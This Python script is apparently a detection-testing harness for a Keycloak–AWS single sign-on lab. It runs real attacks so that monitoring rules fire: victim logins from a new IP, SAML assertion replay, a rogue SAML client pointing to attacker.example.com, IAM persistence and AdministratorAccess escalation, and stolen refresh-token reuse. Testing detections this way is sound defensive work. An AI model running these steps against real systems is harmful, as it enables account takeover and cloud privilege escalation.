#!/usr/bin/env python3
"""
Federation SSO — Attack Simulation Script
Performs REAL attacks against Keycloak and AWS.
Run from a SEPARATE machine so your IP differs from the server IP.

Required env vars:
  KEYCLOAK_URL         e.g. http://keycloak.nt524project.uk
  KEYCLOAK_REALM       default: multicloud
  KEYCLOAK_ADMIN_USER  default: __KEYCLOAK_ADMIN_USER__
  KEYCLOAK_ADMIN_PASS  admin password
  KC_USER              victim username  default: alice
  KC_PASS              victim password
  AWS_ROLE_ARN         arn:aws:iam::ACCOUNT:role/KeycloakFederatedAccess
  AWS_PRINCIPAL_ARN    arn:aws:iam::ACCOUNT:saml-provider/KeycloakSAML
  AWS_PROFILE          AWS CLI profile with IAM permissions (for R5 AWS High-Risk)
"""

import os
import re
import sys
import time
import uuid
import subprocess
import requests

NON_INTERACTIVE = "--all" in sys.argv


def prompt(msg, default=""):
    if NON_INTERACTIVE:
        print(f"  {msg}{default}  [auto]")
        return default
    return input(msg).strip() or default


# ──────────────────────────────────────────────
# Config
# ──────────────────────────────────────────────

KEYCLOAK_URL      = os.environ.get("KEYCLOAK_URL",        "http://localhost:8080")
KEYCLOAK_REALM    = os.environ.get("KEYCLOAK_REALM",      "multicloud")
KC_ADMIN_USER     = os.environ.get("KEYCLOAK_ADMIN_USER", "__KEYCLOAK_ADMIN_USER__")
KC_ADMIN_PASS     = os.environ.get("KEYCLOAK_ADMIN_PASS", "")
KC_USER               = os.environ.get("KC_USER",               "alice")
KC_PASS               = os.environ.get("KC_PASS",               "")
KC_CLIENT_ID          = os.environ.get("KC_CLIENT_ID",          "attack-sim")
AWS_ROLE_ARN          = os.environ.get("AWS_ROLE_ARN",          "")
AWS_PRINCIPAL_ARN     = os.environ.get("AWS_PRINCIPAL_ARN",     "")
AWS_PROFILE           = os.environ.get("AWS_PROFILE",           "nt524-autoresponse")
AWS_SAML_CLIENT_NAME  = os.environ.get("AWS_SAML_CLIENT_NAME",  "aws")
RESPONDER_URL         = os.environ.get("RESPONDER_URL",         "http://172.23.0.1:9000")

AWS_STS_URL = "https://sts.amazonaws.com/"


# ──────────────────────────────────────────────
# Print helpers
# ──────────────────────────────────────────────

def ok(msg):   print(f"  \033[92m✔\033[0m {msg}")
def err(msg):  print(f"  \033[91m✘\033[0m {msg}")
def info(msg): print(f"  \033[94m→\033[0m {msg}")
def warn(msg): print(f"  \033[93m!\033[0m {msg}")


# ──────────────────────────────────────────────
# Keycloak helpers
# ──────────────────────────────────────────────

def kc_admin_token():
    r = requests.post(
        f"{KEYCLOAK_URL}/realms/master/protocol/openid-connect/token",
        data={"username": KC_ADMIN_USER, "password": KC_ADMIN_PASS,
              "grant_type": "password", "client_id": "admin-cli"},
        timeout=10
    )
    r.raise_for_status()
    return r.json()["access_token"]


def kc_direct_grant(username, password, client_id=None):
    """Authenticate via direct grant — generates a real LOGIN event in Keycloak."""
    r = requests.post(
        f"{KEYCLOAK_URL}/realms/{KEYCLOAK_REALM}/protocol/openid-connect/token",
        data={
            "grant_type":  "password",
            "client_id":   client_id or KC_CLIENT_ID,
            "username":    username,
            "password":    password,
        },
        timeout=10
    )
    return r.status_code, r.json()


def kc_refresh(refresh_token, client_id=None):
    """Use a refresh token — generates a real REFRESH_TOKEN event in Keycloak."""
    r = requests.post(
        f"{KEYCLOAK_URL}/realms/{KEYCLOAK_REALM}/protocol/openid-connect/token",
        data={
            "grant_type":    "refresh_token",
            "client_id":     client_id or KC_CLIENT_ID,
            "refresh_token": refresh_token,
        },
        timeout=10
    )
    return r.status_code, r.json()


def get_saml_assertion(username, password):
    """
    Login to Keycloak via browser-based SAML flow and return the SAMLResponse value.
    Handles optional OTP prompt interactively.
    """
    session = requests.Session()

    # Start IdP-initiated SAML flow for AWS using the configured SSO URL name
    resp = session.get(
        f"{KEYCLOAK_URL}/realms/{KEYCLOAK_REALM}/protocol/saml/clients/{AWS_SAML_CLIENT_NAME}",
        allow_redirects=True, timeout=10
    )

    # Find login form action URL
    action = re.search(r'action="([^"]+)"', resp.text)
    if not action:
        raise Exception("Could not find Keycloak login form")

    # Submit username and password
    login_resp = session.post(
        action.group(1).replace("&amp;", "&"),
        data={"username": username, "password": password},
        allow_redirects=True, timeout=10
    )

    # Handle OTP form if present
    if "totp" in login_resp.text.lower() or "one-time" in login_resp.text.lower():
        otp_action = re.search(r'action="([^"]+)"', login_resp.text)
        if not otp_action:
            raise Exception("OTP form found but could not parse action")
        otp_code = prompt("  Enter OTP code from Google Authenticator: ", "")
        if not otp_code:
            raise Exception("OTP required but not provided")
        login_resp = session.post(
            otp_action.group(1).replace("&amp;", "&"),
            data={"otp": otp_code},
            allow_redirects=True, timeout=10
        )

    # Extract SAMLResponse from auto-submit form
    saml_match = re.search(r'name="SAMLResponse"\s+value="([^"]+)"', login_resp.text)
    if not saml_match:
        raise Exception("Could not extract SAMLResponse — check credentials")

    return saml_match.group(1)


def assume_role_with_saml(saml_assertion):
    """Call AWS STS AssumeRoleWithSAML directly via HTTP — no AWS CLI needed."""
    if not AWS_ROLE_ARN or not AWS_PRINCIPAL_ARN:
        raise Exception("AWS_ROLE_ARN and AWS_PRINCIPAL_ARN must be set")

    r = requests.post(
        AWS_STS_URL,
        data={
            "Action":        "AssumeRoleWithSAML",
            "Version":       "2011-06-15",
            "RoleArn":       AWS_ROLE_ARN,
            "PrincipalArn":  AWS_PRINCIPAL_ARN,
            "SAMLAssertion": saml_assertion,
        },
        timeout=15
    )
    return r.status_code, r.text


# ──────────────────────────────────────────────
# Scenario 1 — R1 Impossible Travel
# ──────────────────────────────────────────────

def sim_impossible_travel():
    print("\n\033[1m[1] R1 — Impossible Travel / Multi-IP SSO Login\033[0m")
    print("  Logs in as the victim from THIS machine (attacker IP)")
    print("  → If victim is also logged in from another IP, rule fires\n")
    print("  PRE-STEP: Make sure the victim user is already logged in from another machine")
    print("            before running this scenario.\n")

    username = prompt(f"  Victim username (default: {KC_USER}): ", KC_USER)
    password = prompt(f"  Password (default from KC_PASS): ", KC_PASS)
    if not password:
        err("KC_PASS not set — provide password")
        return

    status, data = kc_direct_grant(username, password)
    if status == 200:
        ok(f"Logged in as '{username}' — Keycloak logged a LOGIN event from this machine's IP")
        ok(f"Got access_token (first 30 chars): {data.get('access_token','')[:30]}...")
        info("Rule 'R1 - Impossible Travel' will fire when it sees 2+ IPs for this username")
    else:
        err(f"Login failed: HTTP {status} — {data.get('error_description', data)}")
        return

    info("Rule checks every 1 min, 5-min window")
    info(f"Response: all sessions for '{username}' revoked")
    warn("Watch: tail -f /var/log/auto_response.log")


# ──────────────────────────────────────────────
# Scenario 2 — R3 SAML Assertion Replay
# ──────────────────────────────────────────────

def sim_saml_replay():
    print("\n\033[1m[2] R3 — SAML Assertion Replay\033[0m")
    print("  Gets a real SAML assertion from Keycloak, then POSTs it to AWS twice")
    print("  → CloudTrail logs same assertion ID twice → Kibana fires\n")

    username = prompt(f"  Username (default: {KC_USER}): ", KC_USER)
    password = prompt(f"  Password (default from KC_PASS): ", KC_PASS)
    if not password:
        err("KC_PASS not set")
        return

    print("  Getting SAML assertion from Keycloak...")
    try:
        saml = get_saml_assertion(username, password)
        ok(f"Got SAML assertion ({len(saml)} chars)")
    except Exception as e:
        err(f"Could not get assertion: {e}")
        return

    # POST to AWS twice — first succeeds, second is the replay
    for attempt in range(1, 3):
        label = "original" if attempt == 1 else "REPLAY"
        status, body = assume_role_with_saml(saml)
        if status == 200:
            ok(f"Attempt {attempt} ({label}): AssumeRoleWithSAML succeeded — CloudTrail event logged")
        else:
            # AWS rejects the replay but CloudTrail still logs the attempt
            error_match = re.search(r"<Code>([^<]+)</Code>", body)
            error_code = error_match.group(1) if error_match else "unknown"
            warn(f"Attempt {attempt} ({label}): HTTP {status} ({error_code}) — CloudTrail still logs this")
        time.sleep(1)

    info("Rule 'R3 - SAML Assertion Replay' fires when same assertion_id appears 2+ times in 5 min")
    info(f"Response: EmergencyDeny on AWS IAM role for '{username}' + sessions revoked")
    warn(f"Restore: curl -X POST {RESPONDER_URL}/restore/aws -H 'Content-Type: application/json' -d '{{\"username\":\"{username}\"}}'")
    warn("Watch: tail -f /var/log/auto_response.log")


# ──────────────────────────────────────────────
# Scenario 3 — R4 AssumeRole Volume Spike
# ──────────────────────────────────────────────

def sim_assumerole_spike():
    print("\n\033[1m[3] R4 — AssumeRole Volume Spike\033[0m")
    print("  Gets a SAML assertion then calls AssumeRoleWithSAML 6 times rapidly")
    print("  → CloudTrail logs 6 events for same username → Kibana fires\n")

    username = prompt(f"  Username (default: {KC_USER}): ", KC_USER)
    password = prompt(f"  Password (default from KC_PASS): ", KC_PASS)
    if not password:
        err("KC_PASS not set")
        return

    print("  Getting SAML assertion...")
    try:
        saml = get_saml_assertion(username, password)
        ok(f"Got SAML assertion")
    except Exception as e:
        err(f"Could not get assertion: {e}")
        return

    ok_count = 0
    for i in range(1, 7):
        status, body = assume_role_with_saml(saml)
        if status == 200:
            ok(f"Call #{i}: AssumeRoleWithSAML succeeded — CloudTrail event logged")
            ok_count += 1
        else:
            error_match = re.search(r"<Code>([^<]+)</Code>", body)
            error_code = error_match.group(1) if error_match else "unknown"
            warn(f"Call #{i}: {error_code} — CloudTrail still logs the attempt")
        time.sleep(0.5)

    info(f"{ok_count}/6 calls succeeded — all 6 logged in CloudTrail")
    info("Rule 'R4 - AssumeRole Volume Spike' fires at 5+ calls in 10 min")
    info(f"Response: EmergencyDeny on AWS IAM role for '{username}'")
    warn(f"Restore: curl -X POST {RESPONDER_URL}/restore/aws -H 'Content-Type: application/json' -d '{{\"username\":\"{username}\"}}'")
    warn("Watch: tail -f /var/log/auto_response.log")


# ──────────────────────────────────────────────
# Scenario 4 — R5 New IdP Client Created
# ──────────────────────────────────────────────

def sim_client_created():
    print("\n\033[1m[4] R5 — New IdP Client Created\033[0m")
    print("  Creates a real SAML client in Keycloak via Admin API")
    print("  → Real CLIENT CREATE admin event → Logstash → Kibana fires\n")

    try:
        token = kc_admin_token()
    except Exception as e:
        err(f"Could not get admin token: {e}")
        return

    headers = {"Authorization": f"Bearer {token}", "Content-Type": "application/json"}
    client_id = f"sim-malicious-sp-{uuid.uuid4().hex[:6]}"

    r = requests.post(
        f"{KEYCLOAK_URL}/admin/realms/{KEYCLOAK_REALM}/clients",
        headers=headers,
        json={
            "clientId": client_id,
            "name": client_id,
            "enabled": True,
            "protocol": "saml",
            "redirectUris": ["http://attacker.example.com/saml/acs"],
            "attributes": {"saml.assertion.signature": "false"}
        },
        timeout=10
    )

    if r.status_code == 201:
        client_uuid = r.headers.get("Location", "").split("/")[-1]
        ok(f"Created malicious SAML client '{client_id}'")
        info("Keycloak logged a real CLIENT CREATE admin event")

        cleanup = prompt("\n  Delete the client now? (y/n, default y): ", "y").lower()
        if cleanup != "n":
            dr = requests.delete(
                f"{KEYCLOAK_URL}/admin/realms/{KEYCLOAK_REALM}/clients/{client_uuid}",
                headers=headers, timeout=10
            )
            if dr.status_code == 204:
                ok(f"Deleted '{client_id}' (cleanup done)")
            else:
                warn(f"Delete returned HTTP {dr.status_code} — delete manually in Keycloak admin UI")
    else:
        err(f"Failed to create client: HTTP {r.status_code} — {r.text[:100]}")
        return

    info("Rule 'R5 - New IdP Client Created' fires on any CLIENT CREATE")
    info("Response: admin sessions revoked in master realm")
    warn("Watch: tail -f /var/log/auto_response.log")


# ──────────────────────────────────────────────
# Scenario 5 — AWS High-Risk API Abuse
# ──────────────────────────────────────────────

def sim_aws_abuse():
    print("\n\033[1m[5] AWS High-Risk API Abuse\033[0m")
    print("  Gets federated AWS credentials via SAML, then calls dangerous IAM APIs")
    print("  → Real CloudTrail events → Kibana fires → EmergencyDeny applied\n")

    username = prompt(f"  Username (default: {KC_USER}): ", KC_USER)
    password = prompt(f"  Password (default from KC_PASS): ", KC_PASS)
    if not password:
        err("KC_PASS not set")
        return

    print("  Getting SAML assertion...")
    try:
        saml = get_saml_assertion(username, password)
        ok("Got SAML assertion")
    except Exception as e:
        err(f"Could not get assertion: {e}")
        return

    print("  Assuming IAM role...")
    status, body = assume_role_with_saml(saml)
    if status != 200:
        err(f"AssumeRoleWithSAML failed: HTTP {status}")
        err(body[:200])
        return

    # Parse temporary credentials from STS XML response
    ak   = re.search(r"<AccessKeyId>([^<]+)</AccessKeyId>", body)
    sk   = re.search(r"<SecretAccessKey>([^<]+)</SecretAccessKey>", body)
    st   = re.search(r"<SessionToken>([^<]+)</SessionToken>", body)
    if not (ak and sk and st):
        err("Could not parse credentials from STS response")
        return

    access_key    = ak.group(1)
    secret_key    = sk.group(1)
    session_token = st.group(1)
    ok(f"Got temporary credentials — AccessKeyId: {access_key[:15]}...")

    # Write to a temporary AWS profile
    profile_name = f"sim-attack-{uuid.uuid4().hex[:6]}"
    subprocess.run([
        "aws", "configure", "set", f"profile.{profile_name}.aws_access_key_id", access_key
    ], check=True)
    subprocess.run([
        "aws", "configure", "set", f"profile.{profile_name}.aws_secret_access_key", secret_key
    ], check=True)
    subprocess.run([
        "aws", "configure", "set", f"profile.{profile_name}.aws_session_token", session_token
    ], check=True)
    subprocess.run([
        "aws", "configure", "set", f"profile.{profile_name}.region", "us-east-1"
    ], check=True)

    # Call dangerous IAM APIs — these generate real CloudTrail events
    risky_calls = [
        (["aws", "--profile", profile_name, "iam", "get-role", "--role-name", "KeycloakFederatedAccess"],
         "GetRole — read IAM role config"),
        (["aws", "--profile", profile_name, "iam", "create-access-key", "--user-name", username],
         "CreateAccessKey — persistence attempt"),
        (["aws", "--profile", profile_name, "iam", "attach-role-policy",
          "--role-name", "KeycloakFederatedAccess",
          "--policy-arn", "arn:aws:iam::aws:policy/AdministratorAccess"],
         "AttachRolePolicy — privilege escalation attempt"),
    ]

    for cmd, desc in risky_calls:
        result = subprocess.run(cmd, capture_output=True, text=True)
        if result.returncode == 0:
            ok(f"{desc} — succeeded, CloudTrail logged")
        else:
            warn(f"{desc} — denied (expected), CloudTrail still logged the attempt")
        time.sleep(0.5)

    # Clean up temp profile
    subprocess.run(["aws", "configure", "set", f"profile.{profile_name}.aws_access_key_id", "deleted"],
                   capture_output=True)

    info("Rule 'AWS High-Risk API Call' fires on any dangerous IAM call")
    info(f"Response: EmergencyDeny on AWS IAM role for '{username}'")
    warn(f"Restore: curl -X POST {RESPONDER_URL}/restore/aws -H 'Content-Type: application/json' -d '{{\"username\":\"{username}\"}}'")
    warn("Watch: tail -f /var/log/auto_response.log")


# ──────────────────────────────────────────────
# Scenario 6 — R7 Stolen Refresh Token
# ──────────────────────────────────────────────

def sim_refresh_token_new_ip():
    print("\n\033[1m[6] R7 — Stolen Refresh Token from New IP\033[0m")
    print("  Gets victim's refresh token via direct grant, uses it 3 times from THIS machine")
    print("  → If victim also uses the token from their normal IP, rule fires")
    print("  PRE-STEP: Have the victim logged into an OIDC app on another machine\n")

    username = prompt(f"  Victim username (default: {KC_USER}): ", KC_USER)
    password = prompt(f"  Password (default from KC_PASS): ", KC_PASS)
    if not password:
        err("KC_PASS not set")
        return

    # Get tokens via direct grant (attacker has stolen credentials)
    status, data = kc_direct_grant(username, password)
    if status != 200:
        err(f"Login failed: HTTP {status} — {data.get('error_description', data)}")
        return

    refresh_token = data.get("refresh_token")
    if not refresh_token:
        err("No refresh token in response — check client has refresh tokens enabled")
        return

    ok(f"Got refresh token for '{username}' — simulating stolen token usage")

    # Use the stolen refresh token multiple times from this machine (attacker IP)
    for i in range(1, 4):
        status, data = kc_refresh(refresh_token)
        if status == 200:
            refresh_token = data.get("refresh_token", refresh_token)
            ok(f"Refresh #{i}: REFRESH_TOKEN event logged with THIS machine's IP")
        else:
            err(f"Refresh #{i} failed: {data.get('error', status)}")
        time.sleep(0.5)

    info("Rule 'R7 - Refresh Token from New IP' fires when same username uses refresh from 2+ IPs in 5 min")
    info(f"Response: all sessions for '{username}' revoked")
    warn("Watch: tail -f /var/log/auto_response.log")


# ──────────────────────────────────────────────
# Menu
# ──────────────────────────────────────────────

MENU = """
\033[1m╔══════════════════════════════════════════════════════════════╗
║         Federation SSO — Attack Simulator                    ║
║         Run from attacker machine (different IP)             ║
╠══════════════════════════════════════════════════════════════╣
║                                                              ║
║  [1]  R1 — Impossible Travel                                 ║
║       Login as victim from attacker IP  → revoke sessions   ║
║                                                              ║
║  [2]  R3 — SAML Assertion Replay                             ║
║       Real assertion POSTed to AWS twice → deny IAM         ║
║                                                              ║
║  [3]  R4 — AssumeRole Volume Spike                           ║
║       6 real AssumeRoleWithSAML calls   → deny IAM          ║
║                                                              ║
║  [4]  R5 — New IdP Client Created                            ║
║       Creates rogue SAML client in KC   → revoke sessions   ║
║                                                              ║
║  [5]  AWS High-Risk API Abuse                                ║
║       Real IAM calls with federated creds → deny IAM        ║
║                                                              ║
║  [6]  R7 — Stolen Refresh Token                              ║
║       Use stolen refresh token from new IP → revoke sessions ║
║                                                              ║
║  [q]  Quit                                                   ║
╚══════════════════════════════════════════════════════════════╝\033[0m
"""

HANDLERS = {
    "1": sim_impossible_travel,
    "2": sim_saml_replay,
    "3": sim_assumerole_spike,
    "4": sim_client_created,
    "5": sim_aws_abuse,
    "6": sim_refresh_token_new_ip,
}


def check_env():
    issues = []
    try:
        requests.get(f"{KEYCLOAK_URL}/realms/master", timeout=5)
    except Exception:
        issues.append(f"Keycloak not reachable at {KEYCLOAK_URL}")
    if not KC_PASS:
        issues.append("KC_PASS not set (victim user password — needed for all scenarios)")
    if not KC_ADMIN_PASS:
        issues.append("KEYCLOAK_ADMIN_PASS not set (needed for scenario 4)")
    if not AWS_ROLE_ARN:
        issues.append("AWS_ROLE_ARN not set (needed for scenarios 2, 3, 5)")
    if not AWS_PRINCIPAL_ARN:
        issues.append("AWS_PRINCIPAL_ARN not set (needed for scenarios 2, 3, 5)")
    return issues


def main():
    warnings = check_env()
    if warnings:
        print("\n\033[93m[WARN] Pre-flight check:\033[0m")
        for w in warnings:
            print(f"  ! {w}")

    if NON_INTERACTIVE:
        print("\n\033[1m[--all] Running all 6 scenarios with defaults\033[0m\n")
        for key in ["1", "2", "3", "4", "5", "6"]:
            HANDLERS[key]()
            print()
            time.sleep(2)
        return

    print(MENU)
    while True:
        try:
            choice = input("Select attack [1-6 / q]: ").strip().lower()
        except (EOFError, KeyboardInterrupt):
            print("\nExiting.")
            break

        if choice in ("q", "quit", "exit"):
            print("Exiting.")
            break

        handler = HANDLERS.get(choice)
        if handler:
            handler()
            print()
            input("\nPress Enter to return to menu...")
            print(MENU)
        else:
            print("  Invalid choice. Enter 1-6 or q.")


if __name__ == "__main__":
    main()
